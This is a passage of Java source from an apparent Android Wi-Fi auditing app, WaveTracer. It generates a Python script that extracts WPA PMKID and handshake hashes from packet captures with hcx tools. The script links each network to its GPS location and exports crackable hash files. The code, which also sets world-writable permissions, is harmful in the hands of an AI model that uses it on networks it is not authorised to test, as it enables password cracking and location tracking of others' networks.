        commandLine(command, "APP_MIRROR=${APP_MIRROR:-" + shellQuote(appMirrorPath) + "}");
        commandLine(command, "mkdir -p \"$TMP\" \"$CAP\"");
        commandLine(command, "if ! command -v python3 >/dev/null 2>&1; then");
        commandLine(command, "  echo 'WaveTracer: python3 is missing. Open Ajustes and install dependencies.'");
        commandLine(command, "  exit 1");
        commandLine(command, "fi");
        commandLine(command, "export ROOT TMP CAP POT APP_MIRROR");
        commandLine(command, "python3 <<'WT_PY_EOF'");
        appendSyncPython(command);
        commandLine(command, "WT_PY_EOF");
    }

    private void appendSyncPython(StringBuilder command) {
        commandLine(command, "import csv");
        commandLine(command, "import os");
        commandLine(command, "import re");
        commandLine(command, "import shutil");
        commandLine(command, "import subprocess");
        commandLine(command, "import sys");
        commandLine(command, "import time");
        commandLine(command, "");
        commandLine(command, "ROOT = os.environ.get('ROOT', '/wavetracer')");
        commandLine(command, "TMP = os.environ.get('TMP', os.path.join(ROOT, 'tmp'))");
        commandLine(command, "CAP = os.environ.get('CAP', os.path.join(ROOT, 'captures'))");
        commandLine(command, "POT = os.environ.get('POT', os.path.join(ROOT, 'hashes.potfile'))");
        commandLine(command, "APP_MIRROR = os.environ.get('APP_MIRROR', '')");
        commandLine(command, "LOG = os.path.join(TMP, 'sync.log')");
        commandLine(command, "");
        commandLine(command, "def ensure_dir(path):");
        commandLine(command, "    os.makedirs(path, exist_ok=True)");
        commandLine(command, "");
        commandLine(command, "def log(text):");
        commandLine(command, "    ensure_dir(TMP)");
        commandLine(command, "    with open(LOG, 'a', encoding='utf-8', errors='ignore') as handle:");
        commandLine(command, "        handle.write(text + '\\n')");
        commandLine(command, "");
        commandLine(command, "def run(cmd):");
        commandLine(command, "    log('$ ' + ' '.join(cmd))");
        commandLine(command, "    try:");
        commandLine(command, "        proc = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, errors='replace')");
        commandLine(command, "        if proc.stdout:");
        commandLine(command, "            log(proc.stdout.rstrip())");
        commandLine(command, "        return proc.returncode");
        commandLine(command, "    except Exception as exc:");
        commandLine(command, "        log('ERROR: {}'.format(exc))");
        commandLine(command, "        return 127");
        commandLine(command, "");
        commandLine(command, "def command_exists(name):");
        commandLine(command, "    return shutil.which(name) is not None");
        commandLine(command, "");
        commandLine(command, "def unique_path(path):");
        commandLine(command, "    if not os.path.exists(path):");
        commandLine(command, "        return path");
        commandLine(command, "    base, ext = os.path.splitext(path)");
        commandLine(command, "    index = 1");
        commandLine(command, "    while True:");
        commandLine(command, "        candidate = '{}_{}{}'.format(base, index, ext)");
        commandLine(command, "        if not os.path.exists(candidate):");
        commandLine(command, "            return candidate");
        commandLine(command, "        index += 1");
        commandLine(command, "");
        commandLine(command, "def migrate_legacy_capture_clutter():");
        commandLine(command, "    ensure_dir(TMP)");
        commandLine(command, "    ensure_dir(CAP)");
        commandLine(command, "    legacy = os.path.join(TMP, 'legacy')");
        commandLine(command, "    ensure_dir(legacy)");
        commandLine(command, "    for name in list(os.listdir(CAP)):");
        commandLine(command, "        path = os.path.join(CAP, name)");
        commandLine(command, "        if os.path.isfile(path):");
        commandLine(command, "            if name.endswith('.meta.txt'):");
        commandLine(command, "                try:");
        commandLine(command, "                    os.remove(path)");
        commandLine(command, "                except OSError:");
        commandLine(command, "                    pass");
        commandLine(command, "            else:");
        commandLine(command, "                shutil.move(path, unique_path(os.path.join(legacy, name)))");
        commandLine(command, "        elif os.path.isdir(path):");
        commandLine(command, "            has_pcapng = False");
        commandLine(command, "            for _root, _dirs, files in os.walk(path):");
        commandLine(command, "                if any(item.endswith('.pcapng') for item in files):");
        commandLine(command, "                    has_pcapng = True");
        commandLine(command, "                    break");
        commandLine(command, "            if has_pcapng:");
        commandLine(command, "                shutil.move(path, unique_path(os.path.join(legacy, name)))");
        commandLine(command, "");
        commandLine(command, "def iter_pcapng_files():");
        commandLine(command, "    result = []");
        commandLine(command, "    for root, _dirs, files in os.walk(TMP):");
        commandLine(command, "        for name in files:");
        commandLine(command, "            if name.endswith('.pcapng'):");
        commandLine(command, "                result.append(os.path.join(root, name))");
        commandLine(command, "    return sorted(result)");
        commandLine(command, "");
        commandLine(command, "def hcx_supports_all(hcx):");
        commandLine(command, "    try:");
        commandLine(command, "        help_text = subprocess.check_output([hcx, '-h'], stderr=subprocess.STDOUT, text=True, errors='ignore')");
        commandLine(command, "    except Exception:");
        commandLine(command, "        return False");
        commandLine(command, "    return '--all' in help_text");
        commandLine(command, "");
        commandLine(command, "def extract_hashes(pcapng_files):");
        commandLine(command, "    hcx = shutil.which('hcxpcapngtool')");
        commandLine(command, "    if not hcx:");
        commandLine(command, "        print('WaveTracer: hcxpcapngtool is missing. Open Ajustes and install dependencies.')");
        commandLine(command, "        return");
        commandLine(command, "    use_all = hcx_supports_all(hcx)");
        commandLine(command, "    for pcapng in pcapng_files:");
        commandLine(command, "        base, _ext = os.path.splitext(pcapng)");
        commandLine(command, "        hash_file = base + '.22000'");
        commandLine(command, "        csv_file = base + '.csv'");
        commandLine(command, "        needs_extract = not os.path.exists(hash_file) or os.path.getmtime(hash_file) < os.path.getmtime(pcapng)");
        commandLine(command, "        if not needs_extract and (os.path.exists(csv_file) and os.path.getmtime(csv_file) >= os.path.getmtime(pcapng)):");
        commandLine(command, "            continue");
        commandLine(command, "        cmd = [hcx]");
        commandLine(command, "        if use_all:");
        commandLine(command, "            cmd.append('--all')");
        commandLine(command, "        cmd.extend(['-o', hash_file, '--csv=' + csv_file, pcapng])");
        commandLine(command, "        run(cmd)");
        commandLine(command, "");
        commandLine(command, "def decode_hex_essid(hex_value):");
        commandLine(command, "    if not hex_value:");
        commandLine(command, "        return ''");
        commandLine(command, "    try:");
        commandLine(command, "        decoded = bytes.fromhex(hex_value).decode('utf-8', 'replace')");
        commandLine(command, "        decoded = decoded.replace('\\x00', '').strip()");
        commandLine(command, "        return decoded");
        commandLine(command, "    except Exception:");
        commandLine(command, "        return hex_value.strip()");
        commandLine(command, "");
        commandLine(command, "def parse_hash_line(line):");
        commandLine(command, "    line = line.strip()");
        commandLine(command, "    if not line.startswith('WPA*'):");
        commandLine(command, "        return None");
        commandLine(command, "    parts = line.split('*')");
        commandLine(command, "    if len(parts) < 6:");
        commandLine(command, "        return None");
        commandLine(command, "    if parts[1] == '01':");
        commandLine(command, "        hash_type = 'PMKID'");
        commandLine(command, "        rank = 2");
        commandLine(command, "    elif parts[1] == '02':");
        commandLine(command, "        hash_type = 'HNDSHK'");
        commandLine(command, "        rank = 1");
        commandLine(command, "    else:");
        commandLine(command, "        return None");
        commandLine(command, "    ap = re.sub(r'[^0-9a-f]', '', parts[3].lower()) if len(parts) > 3 else ''");
        commandLine(command, "    essid = decode_hex_essid(parts[5])");
        commandLine(command, "    if not essid:");
        commandLine(command, "        essid = 'hidden_' + (ap[:12] if ap else 'network')");
        commandLine(command, "    return {'essid': essid, 'type': hash_type, 'rank': rank, 'line': line, 'ap': ap, 'bssid': ap}");
        commandLine(command, "");
        commandLine(command, "def parse_decimal_coords(value):");
        commandLine(command, "    numbers = re.findall(r'[-+]?\\d+(?:\\.\\d+)?', value or '')");
        commandLine(command, "    if len(numbers) < 2:");
        commandLine(command, "        return ('NA', 'NA')");
        commandLine(command, "    try:");
        commandLine(command, "        lat = float(numbers[0])");
        commandLine(command, "        lon = float(numbers[1])");
        commandLine(command, "    except ValueError:");
        commandLine(command, "        return ('NA', 'NA')");
        commandLine(command, "    if lat == 0.0 and lon == 0.0:");
        commandLine(command, "        return ('NA', 'NA')");
        commandLine(command, "    if lat < -90 or lat > 90 or lon < -180 or lon > 180:");
        commandLine(command, "        return ('NA', 'NA')");
        commandLine(command, "    return ('{:.7f}'.format(lat), '{:.7f}'.format(lon))");
        commandLine(command, "");
        commandLine(command, "def normalized_header(value):");
        commandLine(command, "    return re.sub(r'[^a-z0-9]+', '', (value or '').lower())");
        commandLine(command, "");
        commandLine(command, "def sniff_delimiter(sample):");
        commandLine(command, "    for delimiter in [',', ';', '\\t']:");
        commandLine(command, "        if delimiter in sample:");
        commandLine(command, "            return delimiter");
        commandLine(command, "    return ','");
        commandLine(command, "");
        commandLine(command, "def read_coords(csv_path):");
        commandLine(command, "    coords = {}");
        commandLine(command, "    if not os.path.exists(csv_path):");
        commandLine(command, "        return coords");
        commandLine(command, "    try:");
        commandLine(command, "        with open(csv_path, 'r', encoding='utf-8', errors='replace', newline='') as handle:");
        commandLine(command, "            sample = handle.read(4096)");
        commandLine(command, "            handle.seek(0)");
        commandLine(command, "            reader = csv.reader(handle, delimiter=sniff_delimiter(sample))");
        commandLine(command, "            header = next(reader, None)");
        commandLine(command, "            if not header:");
        commandLine(command, "                return coords");
        commandLine(command, "            normalized = [normalized_header(item) for item in header]");
        commandLine(command, "            essid_col = next((i for i, value in enumerate(normalized) if 'essid' in value), -1)");
        commandLine(command, "            gps_col = next((i for i, value in enumerate(normalized) if value in ('gpsdd', 'gpsd') or 'gpsdd' in value), -1)");
        commandLine(command, "            if gps_col < 0:");
        commandLine(command, "                gps_col = next((i for i, value in enumerate(normalized) if value.startswith('gps')), -1)");
        commandLine(command, "            if essid_col < 0 or gps_col < 0:");
        commandLine(command, "                return coords");
        commandLine(command, "            for row in reader:");
        commandLine(command, "                if len(row) <= max(essid_col, gps_col):");
        commandLine(command, "                    continue");
        commandLine(command, "                essid = row[essid_col].strip()");
        commandLine(command, "                lat, lon = parse_decimal_coords(row[gps_col])");
        commandLine(command, "                if essid and lat != 'NA':");
        commandLine(command, "                    coords[essid] = (lat, lon)");
        commandLine(command, "    except Exception as exc:");
        commandLine(command, "        log('CSV parse error {}: {}'.format(csv_path, exc))");
        commandLine(command, "    return coords");
        commandLine(command, "");
        commandLine(command, "def normalize_mac(value):");
        commandLine(command, "    return re.sub(r'[^0-9a-f]', '', (value or '').lower())");
        commandLine(command, "");
        commandLine(command, "def valid_capture_time(date_value, time_value):");
        commandLine(command, "    value = '{} {}'.format((date_value or '').strip(), (time_value or '').strip())");
        commandLine(command, "    if re.match(r'^\\d{4}-\\d{2}-\\d{2} \\d{2}:\\d{2}:\\d{2}$', value):");
        commandLine(command, "        return value");
        commandLine(command, "    return ''");
        commandLine(command, "");
        commandLine(command, "def read_capture_times(csv_path):");
        commandLine(command, "    times = {}");
        commandLine(command, "    if not os.path.exists(csv_path):");
        commandLine(command, "        return times");
        commandLine(command, "    try:");
        commandLine(command, "        with open(csv_path, 'r', encoding='utf-8', errors='replace', newline='') as handle:");
        commandLine(command, "            sample = handle.read(4096)");
        commandLine(command, "            handle.seek(0)");
        commandLine(command, "            reader = csv.reader(handle, delimiter=sniff_delimiter(sample))");
        commandLine(command, "            for row in reader:");
        commandLine(command, "                if len(row) < 4:");
        commandLine(command, "                    continue");
        commandLine(command, "                captured_at = valid_capture_time(row[0], row[1])");
        commandLine(command, "                if not captured_at:");
        commandLine(command, "                    continue");
        commandLine(command, "                bssid = normalize_mac(row[2])");
        commandLine(command, "                essid = row[3].strip()");
        commandLine(command, "                keys = []");
        commandLine(command, "                if bssid:");
        commandLine(command, "                    keys.append(bssid)");
        commandLine(command, "                if essid:");
        commandLine(command, "                    keys.append(essid)");
        commandLine(command, "                for key in keys:");
        commandLine(command, "                    if key not in times or captured_at < times[key]:");
        commandLine(command, "                        times[key] = captured_at");
        commandLine(command, "    except Exception as exc:");
        commandLine(command, "        log('Capture time parse error {}: {}'.format(csv_path, exc))");
        commandLine(command, "    return times");
        commandLine(command, "");
        commandLine(command, "def file_capture_time(path):");
        commandLine(command, "    try:");
        commandLine(command, "        return time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(os.path.getmtime(path)))");
        commandLine(command, "    except Exception:");
        commandLine(command, "        return 'NA'");
        commandLine(command, "");
        commandLine(command, "def pick_capture_time(times_by_key, essid, bssid, source_pcapng):");
        commandLine(command, "    bssid = normalize_mac(bssid)");
        commandLine(command, "    if bssid and bssid in times_by_key:");
        commandLine(command, "        return times_by_key[bssid]");
        commandLine(command, "    if essid in times_by_key:");
        commandLine(command, "        return times_by_key[essid]");
        commandLine(command, "    return file_capture_time(source_pcapng)");
        commandLine(command, "");
        commandLine(command, "def safe_name(value):");
        commandLine(command, "    name = re.sub(r'[^A-Za-z0-9_.-]+', '_', value or '').strip('_')");
        commandLine(command, "    if not name:");
        commandLine(command, "        name = 'hidden_network'");
        commandLine(command, "    if name.upper() == 'ALL':");
        commandLine(command, "        name = 'ALL_network'");
        commandLine(command, "    return name[:80]");
        commandLine(command, "");
        commandLine(command, "def read_old_potfile():");
        commandLine(command, "    old = {}");
        commandLine(command, "    if not os.path.exists(POT):");
        commandLine(command, "        return old");
        commandLine(command, "    try:");
        commandLine(command, "        with open(POT, 'r', encoding='utf-8', errors='replace', newline='') as handle:");
        commandLine(command, "            reader = csv.reader(handle)");
        commandLine(command, "            header = next(reader, None)");
        commandLine(command, "            indexes = {name: i for i, name in enumerate(header or [])}");
        commandLine(command, "            for row in reader:");
        commandLine(command, "                if len(row) >= 2:");
        commandLine(command, "                    key_index = indexes.get('bssid', 0)");
        commandLine(command, "                    key = row[key_index] if len(row) > key_index and row[key_index] else row[0]");
        commandLine(command, "                    old[key] = row[1]");
        commandLine(command, "    except Exception as exc:");
        commandLine(command, "        log('Potfile read error: {}'.format(exc))");
        commandLine(command, "    return old");
        commandLine(command, "");
        commandLine(command, "def collect_records(pcapng_files):");
        commandLine(command, "    records = {}");
        commandLine(command, "    for pcapng in pcapng_files:");
        commandLine(command, "        base, _ext = os.path.splitext(pcapng)");
        commandLine(command, "        hash_path = base + '.22000'");
        commandLine(command, "        coords_by_essid = read_coords(base + '.csv')");
        commandLine(command, "        times_by_key = read_capture_times(base + '.csv')");
        commandLine(command, "        if not os.path.exists(hash_path):");
        commandLine(command, "            continue");
        commandLine(command, "        with open(hash_path, 'r', encoding='utf-8', errors='replace') as handle:");
        commandLine(command, "            for line in handle:");
        commandLine(command, "                parsed = parse_hash_line(line)");
        commandLine(command, "                if not parsed:");
        commandLine(command, "                    continue");
        commandLine(command, "                essid = parsed['essid']");
        commandLine(command, "                lat, lon = coords_by_essid.get(essid, ('NA', 'NA'))");
        commandLine(command, "                captured_at = pick_capture_time(times_by_key, essid, parsed.get('bssid', ''), pcapng)");
        commandLine(command, "                current = records.get(essid)");
        commandLine(command, "                if current is None or parsed['rank'] > current['rank']:");
        commandLine(command, "                    parsed['lat'] = lat");
        commandLine(command, "                    parsed['lon'] = lon");
        commandLine(command, "                    if current is not None and lat == 'NA' and current.get('lat') != 'NA':");
        commandLine(command, "                        parsed['lat'] = current.get('lat', 'NA')");
        commandLine(command, "                        parsed['lon'] = current.get('lon', 'NA')");
        commandLine(command, "                    parsed['captured_at'] = captured_at");
        commandLine(command, "                    parsed['pcapng'] = pcapng");
        commandLine(command, "                    parsed['bssid'] = parsed.get('bssid', '')");
        commandLine(command, "                    records[essid] = parsed");
        commandLine(command, "                elif current is not None and lat != 'NA':");
        commandLine(command, "                    current['lat'] = lat");
        commandLine(command, "                    current['lon'] = lon");
        commandLine(command, "                elif current is not None and current.get('captured_at', 'NA') == 'NA' and captured_at != 'NA':");
        commandLine(command, "                    current['captured_at'] = captured_at");
        commandLine(command, "    return records");
        commandLine(command, "");
        commandLine(command, "def reset_exports():");
        commandLine(command, "    ensure_dir(CAP)");
        commandLine(command, "    for name in list(os.listdir(CAP)):");
        commandLine(command, "        path = os.path.join(CAP, name)");
        commandLine(command, "        try:");
        commandLine(command, "            if os.path.isdir(path):");
        commandLine(command, "                shutil.rmtree(path)");
        commandLine(command, "            else:");
        commandLine(command, "                os.remove(path)");
        commandLine(command, "        except OSError as exc:");
        commandLine(command, "            log('Export cleanup error {}: {}'.format(path, exc))");
        commandLine(command, "");
        commandLine(command, "def good_file(path):");
        commandLine(command, "    return os.path.exists(path) and os.path.getsize(path) > 24");
        commandLine(command, "");
        commandLine(command, "def create_pcap(hash_file, source_pcapng, output_pcap):");
        commandLine(command, "    hcxhash2cap = shutil.which('hcxhash2cap')");
        commandLine(command, "    if hcxhash2cap:");
        commandLine(command, "        run([hcxhash2cap, '--pmkid-eapol=' + hash_file, '-c', output_pcap])");
        commandLine(command, "        if good_file(output_pcap):");
        commandLine(command, "            return");
        commandLine(command, "    editcap = shutil.which('editcap')");
        commandLine(command, "    if editcap:");
        commandLine(command, "        run([editcap, '-F', 'libpcap', source_pcapng, output_pcap])");
        commandLine(command, "        if good_file(output_pcap):");
        commandLine(command, "            return");
        commandLine(command, "    tshark = shutil.which('tshark')");
        commandLine(command, "    if tshark:");
        commandLine(command, "        run([tshark, '-r', source_pcapng, '-w', output_pcap, '-F', 'pcap'])");
        commandLine(command, "");
        commandLine(command, "def write_potfile(records):");
        commandLine(command, "    with open(POT, 'w', encoding='utf-8', newline='') as handle:");
        commandLine(command, "        writer = csv.writer(handle)");
        commandLine(command, "        writer.writerow(['essid', 'tipo_hash', 'bssid', 'lat', 'lon', 'captured_at'])");
        commandLine(command, "        for essid in sorted(records, key=lambda item: item.lower()):");
        commandLine(command, "            record = records[essid]");
        commandLine(command, "            writer.writerow([essid, record['type'], record.get('bssid', ''), record.get('lat', 'NA'), record.get('lon', 'NA'), record.get('captured_at', 'NA')])");
        commandLine(command, "");
        commandLine(command, "def write_exports(records):");
        commandLine(command, "    reset_exports()");
        commandLine(command, "    all_dir = os.path.join(CAP, 'ALL')");
        commandLine(command, "    ensure_dir(all_dir)");
        commandLine(command, "    all_hash = os.path.join(all_dir, 'ALL.22000')");
        commandLine(command, "    pcap_outputs = []");
        commandLine(command, "    with open(all_hash, 'w', encoding='utf-8') as all_handle:");
        commandLine(command, "        for essid in sorted(records, key=lambda item: item.lower()):");
        commandLine(command, "            record = records[essid]");
        commandLine(command, "            safe = safe_name(essid)");
        commandLine(command, "            folder = os.path.join(CAP, safe)");
        commandLine(command, "            ensure_dir(folder)");
        commandLine(command, "            hash_path = os.path.join(folder, '{}_{}.22000'.format(safe, record['type']))");
        commandLine(command, "            with open(hash_path, 'w', encoding='utf-8') as handle:");
        commandLine(command, "                handle.write(record['line'] + '\\n')");
        commandLine(command, "            all_handle.write(record['line'] + '\\n')");
        commandLine(command, "            pcap_path = os.path.join(folder, safe + '.pcap')");
        commandLine(command, "            create_pcap(hash_path, record['pcapng'], pcap_path)");
        commandLine(command, "            if good_file(pcap_path):");
        commandLine(command, "                pcap_outputs.append(pcap_path)");
        commandLine(command, "    all_pcap = os.path.join(all_dir, 'ALL.pcap')");
        commandLine(command, "    mergecap = shutil.which('mergecap')");
        commandLine(command, "    if mergecap and pcap_outputs:");
        commandLine(command, "        run([mergecap, '-F', 'pcap', '-w', all_pcap] + pcap_outputs)");
        commandLine(command, "    if not good_file(all_pcap) and len(pcap_outputs) == 1:");
        commandLine(command, "        shutil.copy2(pcap_outputs[0], all_pcap)");
        commandLine(command, "    elif not good_file(all_pcap) and pcap_outputs:");
        commandLine(command, "        hcxhash2cap = shutil.which('hcxhash2cap')");
        commandLine(command, "        if hcxhash2cap:");
        commandLine(command, "            run([hcxhash2cap, '--pmkid-eapol=' + all_hash, '-c', all_pcap])");
        commandLine(command, "");
        commandLine(command, "def chmod_tree(path):");
        commandLine(command, "    try:");
        commandLine(command, "        os.chmod(path, 0o777)");
        commandLine(command, "    except OSError:");
        commandLine(command, "        pass");
        commandLine(command, "    for root, dirs, files in os.walk(path):");
        commandLine(command, "        for name in dirs + files:");
        commandLine(command, "            try:");
        commandLine(command, "                os.chmod(os.path.join(root, name), 0o777)");
        commandLine(command, "            except OSError:");
        commandLine(command, "                pass");
        commandLine(command, "");
        commandLine(command, "def copy_exports_tree(src, dst):");
        commandLine(command, "    shutil.rmtree(dst, ignore_errors=True)");
        commandLine(command, "    ensure_dir(dst)");
        commandLine(command, "    for root, _dirs, files in os.walk(src):");
        commandLine(command, "        rel = os.path.relpath(root, src)");
        commandLine(command, "        target = dst if rel == '.' else os.path.join(dst, rel)");
        commandLine(command, "        ensure_dir(target)");
        commandLine(command, "        for name in files:");
        commandLine(command, "            source = os.path.join(root, name)");
        commandLine(command, "            dest = os.path.join(target, name)");
        commandLine(command, "            try:");
        commandLine(command, "                if os.path.isfile(source):");
        commandLine(command, "                    shutil.copy2(source, dest)");
        commandLine(command, "            except (OSError, shutil.Error) as exc:");
        commandLine(command, "                log('Mirror skipped {}: {}'.format(source, exc))");
        commandLine(command, "");
        commandLine(command, "def mirror_outputs():");
        commandLine(command, "    if not APP_MIRROR:");
        commandLine(command, "        return");
        commandLine(command, "    ensure_dir(APP_MIRROR)");
        commandLine(command, "    shutil.copy2(POT, os.path.join(APP_MIRROR, 'hashes.potfile'))");
        commandLine(command, "    exports = os.path.join(APP_MIRROR, 'exports')");
        commandLine(command, "    exports_tmp = os.path.join(APP_MIRROR, 'exports.tmp')");
        commandLine(command, "    copy_exports_tree(CAP, exports_tmp)");
        commandLine(command, "    if os.path.exists(exports):");
        commandLine(command, "        shutil.rmtree(exports, ignore_errors=True)");
        commandLine(command, "    try:");
        commandLine(command, "        os.replace(exports_tmp, exports)");
        commandLine(command, "    except OSError:");
        commandLine(command, "        shutil.rmtree(exports, ignore_errors=True)");
        commandLine(command, "        shutil.move(exports_tmp, exports)");
        commandLine(command, "    chmod_tree(APP_MIRROR)");
        commandLine(command, "");
        commandLine(command, "ensure_dir(ROOT)");
        commandLine(command, "ensure_dir(TMP)");
        commandLine(command, "ensure_dir(CAP)");
        commandLine(command, "with open(LOG, 'w', encoding='utf-8') as handle:");
        commandLine(command, "    handle.write('WaveTracer sync\\n')");
        commandLine(command, "migrate_legacy_capture_clutter()");
        commandLine(command, "pcapng_files = iter_pcapng_files()");
        commandLine(command, "extract_hashes(pcapng_files)");
        commandLine(command, "old_records = read_old_potfile()");
        commandLine(command, "records = collect_records(pcapng_files)");
        commandLine(command, "new_count = sum(1 for essid, record in records.items() if old_records.get(record.get('bssid') or essid) != record['type'])");
        commandLine(command, "write_potfile(records)");
        commandLine(command, "write_exports(records)");
        commandLine(command, "mirror_outputs()");
        commandLine(command, "chmod_tree(ROOT)");
        commandLine(command, "print('NUEVOS HASHES: {}'.format(new_count))");
        commandLine(command, "print('HASHES TOTALES: {}'.format(len(records)))");
        commandLine(command, "print('Potfile: {}'.format(POT))");
    }

    private void loadSyncedCaptures() {
        File sharedDir = getSharedWaveTracerDir();
        File potfile = sharedDir == null ? null : new File(sharedDir, "hashes.potfile");
        if (potfile == null || !potfile.exists()) {
            if (capturesStatusView != null) {
                capturesStatusView.setText("No hay hashes sincronizados aun.");
            }
            if (downloadAllButton != null) {
                downloadAllButton.setEnabled(false);
            }
            showCaptureMessage("Pulsa Sync hashes o ejecuta RUN para generar " + POTFILE + ".");
            return;
        }

        CaptureSummary summary = readCaptureSummary(potfile);
        renderCaptureSummary(summary);
    }

    private CaptureSummary readCaptureSummary(File potfile) {
        CaptureSummary summary = new CaptureSummary();
        BufferedReader reader = null;
        try {
            reader = new BufferedReader(new FileReader(potfile));
            String line;
            boolean first = true;
            Map<String, Integer> indexes = new LinkedHashMap<String, Integer>();
            while ((line = reader.readLine()) != null) {
                if (first) {
                    first = false;
                    if (line.toLowerCase(Locale.US).startsWith("essid,")) {
                        String[] header = parseCsvLine(line);
                        for (int i = 0; i < header.length; i++) {
                            indexes.put(header[i].trim().toLowerCase(Locale.US), Integer.valueOf(i));
                        }
                        continue;
                    }
                }
                String[] values = parseCsvLine(line);
                if (values.length < 2) {
                    continue;
                }
                String essid = csvValue(values, indexes, "essid", 0);
                String type = csvValue(values, indexes, "tipo_hash", 1).toUpperCase(Locale.US);
                if (essid.length() == 0 || type.length() == 0) {
                    continue;
                }
                String bssid = csvValue(values, indexes, "bssid", -1);
                String lat = indexes.containsKey("lat") ? csvValue(values, indexes, "lat", 3) : (values.length > 2 ? values[2].trim() : "NA");
                String lon = indexes.containsKey("lon") ? csvValue(values, indexes, "lon", 4) : (values.length > 3 ? values[3].trim() : "NA");
                String capturedAt = indexes.containsKey("captured_at") ? csvValue(values, indexes, "captured_at", 5) : "NA";
                CaptureRecord record = new CaptureRecord(essid, type, bssid, lat, lon, capturedAt);
                summary.records.put(essid, record);
            }
        } catch (IOException ignored) {
        } finally {
            if (reader != null) {
                try {
                    reader.close();
                } catch (IOException ignored) {
                }
            }
        }
        int count = summary.records.size();
        summary.statusLine = count == 1 ? "1 hash sincronizado." : count + " hashes sincronizados.";
        return summary;
    }

    private String csvValue(String[] values, Map<String, Integer> indexes, String key, int fallbackIndex) {
        int index = fallbackIndex;
        Integer mapped = indexes.get(key);
        if (mapped != null) {
            index = mapped.intValue();
        }
        if (index < 0 || index >= values.length) {
            return "";
        }
        return values[index].trim();
    }

    private void renderCaptureSummary(CaptureSummary summary) {
        if (capturesStatusView != null) {
            capturesStatusView.setText(summary.statusLine);
        }
        if (downloadAllButton != null) {
            downloadAllButton.setEnabled(summary.records.size() > 0);
        }
        if (captureResultsList == null) {
            return;
        }
        captureResultsList.removeAllViews();
        if (summary.records.size() == 0) {
            showCaptureMessage("No hay PMKID ni HNDSHK extraidos.");
            return;
        }
        for (CaptureRecord record : summary.records.values()) {
            LinearLayout.LayoutParams params = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            params.setMargins(0, 0, 0, dp(8));
            captureResultsList.addView(captureRow(record), params);
        }
    }

    private void showCaptureMessage(String message) {
        if (captureResultsList == null) {
            return;
        }
        captureResultsList.removeAllViews();
        captureResultsList.addView(captureMessage(message), new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
    }

    private TextView captureMessage(String message) {
        TextView view = body(message);
        view.setPadding(dp(12), dp(12), dp(12), dp(12));
        view.setBackground(roundedBackground(Color.rgb(244, 246, 249), Color.rgb(218, 225, 234), 8));
        return view;
    }

    private View captureRow(final CaptureRecord record) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(12), dp(10), dp(10), dp(10));
        row.setBackground(roundedBackground(Color.WHITE, Color.rgb(216, 224, 234), 8));

        LinearLayout textGroup = new LinearLayout(this);
        textGroup.setOrientation(LinearLayout.VERTICAL);

        TextView essid = new TextView(this);
        essid.setText(record.essid);
        essid.setTextSize(16);
        essid.setTextColor(Color.rgb(22, 28, 38));
        essid.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        essid.setMaxLines(2);
        textGroup.addView(essid, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));

        LinearLayout detail = new LinearLayout(this);
        detail.setOrientation(LinearLayout.HORIZONTAL);
        detail.setGravity(Gravity.CENTER_VERTICAL);
        detail.addView(captureTag(record.type, tagBackground(record.type), tagForeground(record.type)));
        if (!"NA".equalsIgnoreCase(record.lat) && !"NA".equalsIgnoreCase(record.lon)) {
            TextView coords = body(record.lat + ", " + record.lon);
            LinearLayout.LayoutParams coordsParams = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.WRAP_CONTENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            coordsParams.setMargins(dp(8), 0, 0, 0);
            detail.addView(coords, coordsParams);
        }
        textGroup.addView(detail, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        row.addView(textGroup, new LinearLayout.LayoutParams(
                0,
                LinearLayout.LayoutParams.WRAP_CONTENT,
                1));

        Button download = primaryButton("Descargar");
        download.setMinHeight(dp(40));
        download.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                downloadNetworkExport(record);
            }
        });
        row.addView(download, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        return row;
    }

    private int tagBackground(String type) {
        return "PMKID".equals(type) ? Color.rgb(219, 246, 235) : Color.rgb(226, 237, 255);
    }

    private int tagForeground(String type) {
        return "PMKID".equals(type) ? Color.rgb(19, 104, 72) : Color.rgb(31, 78, 151);
    }

    private TextView captureTag(String text, int background, int foreground) {
        TextView tag = new TextView(this);
        tag.setText(text);
        tag.setTextSize(12);
        tag.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        tag.setTextColor(foreground);
        tag.setPadding(dp(8), dp(4), dp(8), dp(4));
        tag.setBackground(roundedBackground(background, Color.TRANSPARENT, 8));
        return tag;
    }

    private void downloadAllExports() {
        File exportsDir = getExportsMirrorDir();
        File allDir = exportsDir == null ? null : new File(exportsDir, "ALL");
        downloadExportDir(allDir, "ALL");
    }

    private void downloadNetworkExport(CaptureRecord record) {
        File exportsDir = getExportsMirrorDir();
        File networkDir = exportsDir == null ? null : new File(exportsDir, safeName(record.essid));
        downloadExportDir(networkDir, record.essid);
    }

    private void downloadExportDir(File dir, String label) {
        if (dir == null || !dir.exists() || !dir.isDirectory()) {
            Toast.makeText(this, "No hay exportacion local para " + label + ". Ejecuta Sync hashes.", Toast.LENGTH_LONG).show();
            return;
        }
        File[] files = dir.listFiles();
        if (files == null || files.length == 0) {
            Toast.makeText(this, "La exportacion esta vacia.", Toast.LENGTH_LONG).show();
            return;
        }
        int copied = 0;
        for (File file : files) {
            if (!file.isFile()) {
                continue;
            }
            String name = file.getName().toLowerCase(Locale.US);
            if (name.endsWith(".22000") || name.endsWith(".pcap") || name.endsWith(".pcapng")) {
                if (copyToDownloads(file)) {
                    copied++;
                }
            }
        }
        if (copied == 0) {
